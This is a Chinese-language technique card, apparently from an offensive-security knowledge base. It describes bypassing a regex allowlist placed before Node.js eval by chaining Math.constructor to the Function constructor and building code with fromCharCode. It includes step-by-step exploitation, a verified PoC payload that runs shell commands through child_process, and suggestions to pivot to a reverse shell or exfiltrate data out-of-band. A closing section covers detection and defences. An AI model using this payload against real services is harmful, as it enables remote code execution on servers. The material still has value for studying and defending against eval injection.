---
id: web-nodejs-eval-math-constructor-allowlist-bypass
title: eval 正则白名单只放行 Math 与运算符：Math.constructor 取 Function 并用 fromCharCode 构造字符串 RCE
type: scenario
domain: web
path: web/nodejs
technique: nodejs-eval-math-constructor-allowlist-bypass
aliases:
- saferEval 绕过
- Math.constructor 逃逸
- 字符白名单 eval
- Math.fromCharCode 构造字符串
- 正则白名单代码执行
tags:
- nodejs
- eval
- allowlist
- math-constructor
- fromcharcode
- child-process
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V804
  verified_at: '2026-11-15T06:10:01+08:00'
  notes: 已对照原文全文与 7 张图片核对：saferEval 正则、(Math=>...)(Math+1) 箭头自调用、Math.fromCharCode 码点数组、Math=Math.constructor 后编译执行、题目前置 md5(first+keys)==md5(second+keys) 的数组类型混淆均与原文一致。核对中发现并已修正原文/卡片表述错误：全局 Math.constructor===Object 而非 Function，载荷之所以可用是因为形参 Math 接收到 Math+1 字符串（'[object Math]1'），Math.constructor 实为 String、String.constructor 为 Function。本机 CJS 文件复跑修正后的卡片 PoC：正则删除后 leftover 为空，execSync('whoami') 返回 Administrator，端到端成立。未验证点：execSync('id') 为 Linux 命令示例，未对目标运行；frontmatter 无 sources/source_url。
---

## 一句话结论

当 eval 前用一个正则做“允许列表”校验、只放行 `Math`、`Math.任意方法`、数字、运算符与括号时，攻击者可以用箭头函数自调用把形参 `Math` 绑定为 `Math+1` 得到的字符串，沿 `Math.constructor`（String）与 `Math.constructor.constructor`（Function）取到构造器，再用 `Math.fromCharCode(...)` 按数字生成任意字符串，最终构造并执行 `process.mainModule.require('child_process').execSync(...)`，字符白名单形同虚设。

## 原理

- 典型校验是先把匹配项全部删掉再看剩余内容：`str.replace(/(?:Math(?:\.\w+)?)|[()+\-*/&|^%<>=,?:]|(?:\d+\.?\d*(?:e\d+)?)| /g, '')`，剩余非空则拒绝。也就是说，输入必须完全由这些 token 组成：`Math`、`Math.单词`、数字、运算符、括号、空格。
- `Math(?:\.\w+)?` 放行了 `Math` 以及任意 `Math.<标识符>`，其中就包括 `Math.constructor` 与 `Math.fromCharCode`。注意全局 `Math` 对象的 `constructor` 是 `Object` 而非 `Function`；真正的技巧在箭头函数参数：`(Math=>...)(Math+1)` 把 `Math` 形参绑定为字符串 `"[object Math]1"`，此时 `Math.constructor` 是 `String`，`Math.constructor.constructor` 才是 `Function`。
- `Math.fromCharCode(114,101,...)`（即形参字符串的 `String.fromCharCode`）只用数字和括号就能生成任意字符串（例如 `return process.mainModule.require('child_process').execSync('id')`），源码中不需要出现字母标识符或引号字面量。
- 形参 `Math` 被重新赋值为 `Math.constructor`（String）后，`Math.constructor(code)()` 即 `String.constructor` 即 `Function(code)()`，把生成的字符串编译为函数并执行；Function 构造出的函数在全局作用域运行，可访问 `process`，进而用 `global.process.mainModule.require('child_process')` 或 `_load` 执行系统命令（Function 作用域内没有 `require` 变量）。
- 关键的一步是箭头函数自调用 `(Math=>...)(Math+1)`：向形参 `Math` 传入的是 `Math+1` 求值得到的字符串（`"[object Math]1"`），从而把 `Math.constructor` 从 Object 变成 String；箭头、等号、大于号、括号都在白名单里，函数体只用括号不需要 `{}`，整条载荷不含任何引号或 `Function`/`String` 标识符，可通过字符白名单校验。
- 这类“允许列表”只约束字符集合，不约束语义：白名单里只要存在任何一个能到达 Function 构造器的对象（`Math`、`[]`、`''` 等），代码执行能力就回来了。

## 触发条件

- 用户输入进入 eval，前置过滤是可枚举字符的正则白名单，且放行了 `Math`（或其他对象字面量）与数字/运算符/括号。
- 服务端 Node 进程可访问 `process`/child_process，且 eval 不在有效隔离的沙箱中。
- 允许的输入长度足够容纳 fromCharCode 的数字串（通常几百字符）。

## 利用步骤

1. 还原/猜测过滤正则，先提交只含允许 token 的表达式（如 `Math+1`）确认能通过。
2. 注意全局 `Math.constructor` 是 `Object`；必须在箭头函数里让形参接收 `Math+1` 字符串，才能经 `Math.constructor`（String）与 `Math.constructor.constructor`（Function）到达 Function 构造器。
3. 用 `Math.fromCharCode(码点数组)` 生成命令执行字符串；码点可用本地脚本把目标字符串逐字符转成 ASCII。
4. 构造箭头函数自调用 `(Math=>...)(Math+1)`，函数体内先把 `Math` 赋值为 `Math.constructor`（String），再用 `Math.fromCharCode(...)` 生成字符串、用 `Math.constructor(...)()`（Function）编译执行，例如 `(Math=>(Math=Math.constructor,Math.constructor(Math.fromCharCode(...))()))(Math+1)`。
5. 把命令输出回显到响应，或改为反弹 shell；若命令执行没有回显，用 fs 写文件或 DNS/HTTP 外带验证。

## PoC

```js
// 生成字符串：return process.mainModule.require('child_process').execSync('id')
// 对应码点：114,101,116,117,114,110,32,112,114,111,99,101,115,115,46,109,97,105,110,77,111,100,117,108,101,46,114,101,113,117,105,114,101,40,39,99,104,105,108,100,95,112,114,111,99,101,115,115,39,41,46,101,120,101,99,83,121,110,99,40,39,105,100,39,41
(Math=>
    (Math = Math.constructor,
     Math.constructor(
        Math.fromCharCode(114,101,116,117,114,110,32,112,114,111,99,101,115,115,46,109,97,105,110,77,111,100,117,108,101,46,114,101,113,117,105,114,101,40,39,99,104,105,108,100,95,112,114,111,99,101,115,115,39,41,46,101,120,101,99,83,121,110,99,40,39,105,100,39,41))()
    )
)(Math + 1)
```

```text
# 该载荷在只放行 Math/Math.xxx、数字、运算符、括号、空格的白名单下，
# 正则删除匹配项后只剩空白，后续 eval 就会执行它。
```

## 变体与关联

- 变体：白名单放行其他对象时，可用 `[].constructor`（Array）、`"".constructor`（String）等先取构造器再 `.constructor` 得到 Function，效果与 Math.constructor 相同。
- 变体：字符串被禁时用 `fromCharCode`、模板字符串、十六进制/Unicode 转义、Base64 等构造被禁字面量，见通用字符串构造卡。
- 关联：[[web-nodejs-js-keyword-regex-string-construction-bypass]]（关键字黑名单的等价字符串构造）、[[web-nodejs-eval-jsfuck-char-whitelist-rce]]（只允许 JSFuck 字符集时用 JSFuck 编码）、[[binary-pwn-sandbox-escape-nodejs-vm-waf-reflect-ownkeys-bypass]]（vm 沙箱外层关键字 WAF 的同类绕过）、[[web-nodejs-express-object-tostring-md5-equal-bypass]]（同题前置的 JS 类型混淆校验绕过）。
- 边界：如果白名单连任何标识符都禁止（只放行数字与算术运算符），Math.constructor 链就不可用；如果 eval 在 vm/vm2 沙箱内执行，还需先完成沙箱逃逸。

## 检测与防御

- 防御：不要用 eval 执行用户可控表达式；改用专用表达式解析器 + AST 白名单，或只解析 JSON 数值。求值上下文中不暴露 Math、Object、String 等可链到 Function 的对象。
- 防御：如必须用沙箱，使用经过安全审计的隔离运行时并保持更新（Node 内置 vm 不是安全边界，vm2 历史漏洞多）。
- 检测：请求中出现 `constructor`、`fromCharCode`、`__proto__`、`mainModule` 等 token；eval 输入长度异常；Node 进程出现异常子进程或外连。
- 认识边界：字符正则白名单无法约束语义，任何可到达 Function 的引用都足以恢复代码执行。
